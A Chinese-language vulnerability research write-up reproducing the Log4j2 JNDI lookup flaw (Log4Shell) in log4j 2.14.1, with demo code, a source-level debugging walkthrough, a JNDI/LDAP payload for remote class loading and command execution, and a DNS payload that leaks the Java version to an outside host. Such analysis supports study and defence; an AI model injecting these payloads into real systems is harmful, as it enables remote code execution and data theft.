---
title: "Log4j2复现"
slug: cfet4g96poi3on47
doc_id: 264528303
category: "漏洞研究"
path: "漏洞研究 / 组件 / Log4j2"
created: 2026-04-06 06:57
updated: 2026-09-02 01:42
words: 8242
yuque: https://www.yuque.com/jiangyueshi-xoot8/eptvim/cfet4g96poi3on47
---
# Log4j2开发
## 环境
jdk是8u66

```java
    <dependencies>
        <dependency>
            <groupId>commons-collections</groupId>
            <artifactId>commons-collections</artifactId>
            <version>3.2.1</version>
        </dependency>
        <dependency>
            <groupId>org.apache.logging.log4j</groupId>
            <artifactId>log4j-core</artifactId>
            <version>2.14.1</version>
        </dependency>
        <dependency>
            <groupId>org.apache.logging.log4j</groupId>
            <artifactId>log4j-api</artifactId>
            <version>2.14.1</version>
        </dependency>
        <dependency>
            <groupId>junit</groupId>
            <artifactId>junit</artifactId>
            <version>4.12</version>
            <scope>test</scope>
        </dependency>
    </dependencies>
```

## Demo 实现
主要就是走一遍基础的开发流程，知道Log4j2是怎么用的就可以了

<font style="color:rgb(80, 80, 92);">log4j 和 log4j2 都是日志管理工具，相比于 log4j，log4j2 一步步变得越来越主流，现在市场很很多的项目都是 slf4j + log4j2</font>

---

这里我们使用的是xml文件的方式来实现的，当然，用yaml，properties都可以

在resources目录下新建一个log4j2.xml

```java
<?xml version="1.0" encoding="UTF-8"?>  

<configuration status="info">    
 <Properties>  
 <Property name="pattern1">[%-5p] %d %c - %m%n</Property>  
 <Property name="pattern2">  
 =========================================%n 日志级别：%p%n 日志时间：%d%n 所属类名：%c%n 所属线程：%t%n 日志信息：%m%n  
        </Property>  
 <Property name="filePath">logs/myLog.log</Property>  
 </Properties>  
 <appenders> <Console name="Console" target="SYSTEM_OUT">  
 <PatternLayout pattern="${pattern1}"/>  
 </Console> <RollingFile name="RollingFile" fileName="${filePath}"  
 filePattern="logs/$${date:yyyy-MM}/app-%d{MM-dd-yyyy}-%i.log.gz">  
 <PatternLayout pattern="${pattern2}"/>  
 <SizeBasedTriggeringPolicy size="5 MB"/>  
 </RollingFile> 
	</appenders> 
	<loggers> 
		<root level="info">  
 <appender-ref ref="Console"/>  
 <appender-ref ref="RollingFile"/>  
 </root> 
</loggers>
</configuration>
```

写一个demo

```java
package moon5.fun;


import org.apache.logging.log4j.LogManager;
import org.apache.logging.log4j.Logger;

import java.util.function.LongFunction;

public class Log4j2Demo01 {
    public static void main(String[] args) {
        Logger logger = LogManager.getLogger(LongFunction.class);
        logger.trace("trace level");
        logger.info("info level");
        logger.debug("debug level");
        logger.error("error level");
        logger.warn("warn level");
        logger.fatal("fatal level");
    }
}

```

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775460206991-877eef09-66f9-44d2-98b9-20ffb3871f7f.png)



# Log4j2漏洞分析
## 影响版本
<font style="color:rgb(80, 80, 92);">2.x <= log4j <= 2.15.0-rc1</font>

## 漏洞分析
重新构建一个demo，模拟真实开发场景中获取username并输出到日志中

```java
package moon5.fun;

import org.apache.logging.log4j.LogManager;
import org.apache.logging.log4j.Logger;

import java.util.Scanner;
import java.util.function.LongFunction;

public class Log4j2Demo02 {
    public static void main(String[] args) {
        Logger logger = LogManager.getLogger(LongFunction.class);
        Scanner scanner = new Scanner(System.in);
        String username = scanner.next();
        if (username != null) {
            logger.info("User {} login in!", username);
        }
        else {
            logger.info("User {} not exists!", username);
        }
    }
}
```

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775460648943-4c3ea8e3-f4c7-4cd2-8eb6-60c2067b0764.png)

这里我们输入的username是可控的，我们尝试将username改成${java:os}![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775460717161-02722b56-9a30-483a-b197-1d6d21e2a5f8.png)

这里并没有打印出${java:os}，而是打印出了我们的系统信息

查阅官方文档可以看到，这是api自带的功能

[Lookups :: Apache Log4j](https://logging.apache.org/log4j/2.x/manual/lookups.html#JavaLookup)

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775460865419-34e67d09-0018-4159-a5d8-0ff1ab759d49.png)

示例：

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775460963549-4c77413f-cbc8-403f-82e3-a91c535e1be6.png)

这里的lookup看着是不是很熟悉，它是基于jndi的，而jndi我们知道它调用lookup方法是存在漏洞的

## EXP复现
结合JNDI的通用利用方式--jndi + ldap远程恶意类加载

起一个LDAP恶意服务器，在vps中开启http服务

之后，username中我们输入

```java
${jndi:ldap://127.0.0.1:1234/恶意ClassName}
```

成功命令执行

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775461497259-6fb01e50-31af-4f03-b37b-3af017b0316b.png)

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775461470603-2e39aae9-e4e2-4ffd-adc9-95cd76c6aef3.png)

## 调试分析
调试前将log4j2的源码下载下来，不然class是无法调试的

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775461693188-69b232f1-ecdd-4689-a4a3-5a7847bc56e7.png)

<font style="color:rgb(80, 80, 92);">我们下个断点在 </font>`<font style="color:rgb(83, 83, 96);">PatternLayout</font>`<font style="color:rgb(80, 80, 92);"> 这个类下的 </font>`<font style="color:rgb(83, 83, 96);">toSerializable()</font>`<font style="color:rgb(80, 80, 92);"> 方法。因为前面的调试很多都是在转来转去，这样太浪费时间了。</font>

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775462127193-923227d3-84ad-4a5f-a8a5-42b3345acdfb.png)![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775462169029-0130fd81-61b6-410b-a8f8-8ee03a6a3c63.png)继续往下走

<font style="color:rgb(80, 80, 92);">两个传进去进行处理的变量，一个是 event，也就是我们 log4j2 需要来进行日志打印的内容；另外一个 buffer，我们会把打印出来的东西写进 buffer。</font>

<font style="color:rgb(80, 80, 92);">跟进format方法，看看这个是怎么对这两个变量进行处理的</font>

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775462415780-db37c32f-46da-4f59-a644-485b405d2cdd.png)

不过这个数据处理方式不是很重要，我们要注意的是<font style="color:rgb(80, 80, 92);">当 i = 7 的时候进入到了另外的一个 format 处理方法</font>

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775462538574-2835b88b-ad31-47f5-b7b3-f0b56999e4cc.png)![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775462565233-c7292611-604f-42c7-8de7-54c7f6c3c300.png)

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775462606153-31baaacc-f25e-4fb7-b9a7-31a543ddb558.png)我个人理解这个循环是把日志打印分为多个部分，但循环到某个特定的部分时会，也就是我们输入的${}，对这一部分进行特殊处理

ok，我们继续跟进这个format方法

这里会判断是否是log4j2的lookups方法，如果是则继续往下走

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775462796599-cd06fcc3-2450-40f3-9939-0a39ba2234c5.png)

之后判断<font style="color:#080808;background-color:#ffffff;">workingBuilder中是否有${，如果存在，则取从$开始直到最后的字符串</font>

<font style="color:#080808;background-color:#ffffff;">可以看到value就是我们输入的payload</font>

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775463014469-1125febd-d89d-47dc-80a3-d17bb7386aa1.png)

跟进replace方法

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775463176250-e95d515d-ca7b-462f-a536-79a27a2f1225.png)

跟进substitute方法，看看是怎么对我们的payload进行处理的

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775463192053-7fc66bad-3cec-4bea-a49e-5bf7cead0cbb.png)

跟进后，subsitute会对我们的payload进行循环，逐字匹配${

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775463386369-73a019bc-47de-49e4-8add-048fa94b5c84.png)

之后继续循环读取，直到读到}，取出${}中间的内容，调用this.subtitue进行处理

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775463522384-f5bc4381-e530-49a2-9c0e-af227e92162e.png)

直接在if中打个断点，F9跳过去

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775463605718-39c47c68-f4ed-4843-8886-840f0ab92844.png)

再次进入substitute，这次直接来到下面，直接在此处打断点，F9跳过去

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775464112888-5a3386df-f2a6-4b6e-b5f5-0fefdaa11427.png)

这里会<font style="color:rgb(80, 80, 92);">将 varName 作为变量传入了 resolveVariable 函数，varName就是${}中的值</font>![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775464222364-63886e3c-7bdb-4306-947b-3edffe848537.png)

跟进

这里会根据我们输入的内容来判断该使用什么解析器

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775464477997-5d64ab7b-3515-4bc8-99b8-74ac6030a32d.png)

因为我们利用的是jndi:XXX，后续就会用到JndiLookup这个解析器

<font style="color:rgb(80, 80, 92);">这里我们看到 </font>`<font style="color:rgb(83, 83, 96);">resolveVariable()</font>`<font style="color:rgb(80, 80, 92);"> 方法里面是调用了 </font>`<font style="color:rgb(83, 83, 96);">lookup()</font>`<font style="color:rgb(80, 80, 92);"> 方法，这个 </font>`<font style="color:rgb(83, 83, 96);">lookup()</font>`<font style="color:rgb(80, 80, 92);"> 方法也就是 jndi 里面原生的方法，在我们让 jndi 去调用 ldap 服务的时候，是调用原生的 </font>`<font style="color:rgb(83, 83, 96);">lookup()</font>`<font style="color:rgb(80, 80, 92);"> 方法的，是存在漏洞的。</font>![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775464629235-93c92884-b726-4c2a-9a72-01579b48123b.png)![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775464648972-6bf0244b-f706-449a-ade2-bc3cd131b99b.png)![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775464712033-9574fda9-22c9-45a0-9592-098e00254410.png)<font style="color:rgb(80, 80, 92);">后续就是常规的JNDI注入了，这里就先不分析了。</font>

<font style="color:rgb(80, 80, 92);"></font>

## <font style="color:rgb(80, 80, 92);">小结</font>
1. <font style="color:rgb(80, 80, 92);">先判断内容中是否有</font>`<font style="color:rgb(83, 83, 96);">${}</font>`<font style="color:rgb(80, 80, 92);">，然后截取</font>`<font style="color:rgb(83, 83, 96);">${}</font>`<font style="color:rgb(80, 80, 92);">中的内容，得到我们的恶意payload</font><font style="color:rgb(80, 80, 92);"> </font>`<font style="color:rgb(83, 83, 96);">jndi:xxx</font>`
2. <font style="color:rgb(80, 80, 92);">后使用</font>`<font style="color:rgb(83, 83, 96);">:</font>`<font style="color:rgb(80, 80, 92);">分割payload，通过前缀来判断使用何种解析器去</font>`<font style="color:rgb(83, 83, 96);">lookup</font>`
3. <font style="color:rgb(80, 80, 92);">支持的前缀包括 </font>`<font style="color:rgb(83, 83, 96);">date, java, marker, ctx, lower, upper, jndi, main, jvmrunargs, sys, env, log4j</font>`<font style="color:rgb(80, 80, 92);">，后续我们的绕过可能会用到这些。</font>

<font style="color:rgb(80, 80, 92);"></font>

# <font style="color:rgb(80, 80, 92);">漏洞利用</font>
## 绕过


## payload总结
### DNS回显
```java
${jndi:dns://${sys:java.version}.xxxxx}
```
